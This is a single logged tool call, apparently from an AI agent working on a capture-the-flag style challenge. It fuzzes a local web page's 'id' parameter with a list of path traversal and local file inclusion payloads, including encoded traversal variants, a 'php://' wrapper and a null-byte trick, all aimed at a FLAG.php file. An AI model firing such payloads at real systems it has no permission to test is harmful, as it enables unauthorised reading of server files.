# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"concurrent":5,"fuzztag":true,"max-body-size":512,"max-requests":20,"url":"http://127.0.0.1:32875/post.php?id={{params(payload)}}","variables":{"payload":["ScriptKiddie.php","nonexist.php","../","php://","..","..%2f","..%252f","%2e%2e/","....//","..;/","ScriptKiddie.php/../../FLAG.php","ScriptKiddie.php/../../../../../../FLAG.php","..\\\\..\\\\FLAG.php","U2NyaXB0S2lkaWllLnBocA==","..%2f..%2f..%2f..%2fFLAG.php","....//....//....//....//FLAG.php%00"]}},"identifier":"lfi_filter_fingerprint_retry"}
```

